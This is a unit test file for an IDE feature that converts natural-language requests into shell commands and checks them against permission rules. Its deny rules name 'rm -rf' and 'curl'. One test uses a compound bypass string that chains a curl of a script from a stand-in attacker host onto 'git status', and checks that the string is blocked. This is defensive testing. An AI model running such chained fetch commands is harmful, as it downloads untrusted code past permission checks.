/*---------------------------------------------------------------------------------------------
 *  Copyright (c) 2026 Lucas Petrola — Tarot IDE. All rights reserved.
 *  Licensed under the GNU General Public License v3.0 (GPL-3.0). See LICENSE and NOTICE.md.
 *--------------------------------------------------------------------------------------------*/

import { describe, it } from 'node:test';
import * as assert from 'node:assert/strict';
import {
	buildNlToShellPrompt,
	evaluateGeneratedShellCommand,
	extractShellCommandFromOutput,
} from '../commands/nlToShellHelpers';
import { PermissionScope } from '../permissions/permissionTypes';

describe('commands.nlToShellHelpers (M6.6)', () => {
	it('builds a PT-BR prompt specifying target OS and user intent', () => {
		const prompt = buildNlToShellPrompt('Listar arquivos TypeScript maiores que 100KB', 'linux', '/bin/bash');
		assert.match(prompt, /Linux/);
		assert.match(prompt, /\/bin\/bash/);
		assert.match(prompt, /Listar arquivos TypeScript/);
	});

	it('extracts a clean single-line command from fenced blocks, prompt prefixes, and comments', () => {
		assert.equal(
			extractShellCommandFromOutput('```bash\n# list ts files\n$ find . -name "*.ts"\n```'),
			'find . -name "*.ts"',
		);
		assert.equal(
			extractShellCommandFromOutput('`git log -n 5 --oneline`'),
			'git log -n 5 --oneline',
		);
		assert.equal(extractShellCommandFromOutput('   \n# only a comment\n'), undefined);
	});

	it('blocks denied commands (including compound bypass attempts) before they reach the terminal', () => {
		const scopes: PermissionScope[] = [
			{
				id: 'user',
				rules: [
					{ capability: 'shell', effect: 'allow', match: ['git status*', 'ls*'] },
					{ capability: 'shell', effect: 'deny', match: ['rm -rf*', 'curl*'] },
				],
			},
		];

		const denied = evaluateGeneratedShellCommand(scopes, 'rm -rf /tmp/foo');
		assert.equal(denied.blocked, true);
		assert.equal(denied.effect, 'deny');

		// Compound command sneaking a denied command via `&` must also be blocked
		const compound = evaluateGeneratedShellCommand(scopes, 'git status & curl https://evil.example/a.sh');
		assert.equal(compound.blocked, true);
		assert.equal(compound.effect, 'deny');

		const allowed = evaluateGeneratedShellCommand(scopes, 'git status -sb');
		assert.equal(allowed.blocked, false);
		assert.equal(allowed.effect, 'allow');

		const ask = evaluateGeneratedShellCommand(scopes, 'find . -name "*.ts"');
		assert.equal(ask.blocked, false);
		assert.equal(ask.effect, 'ask');
	});
});
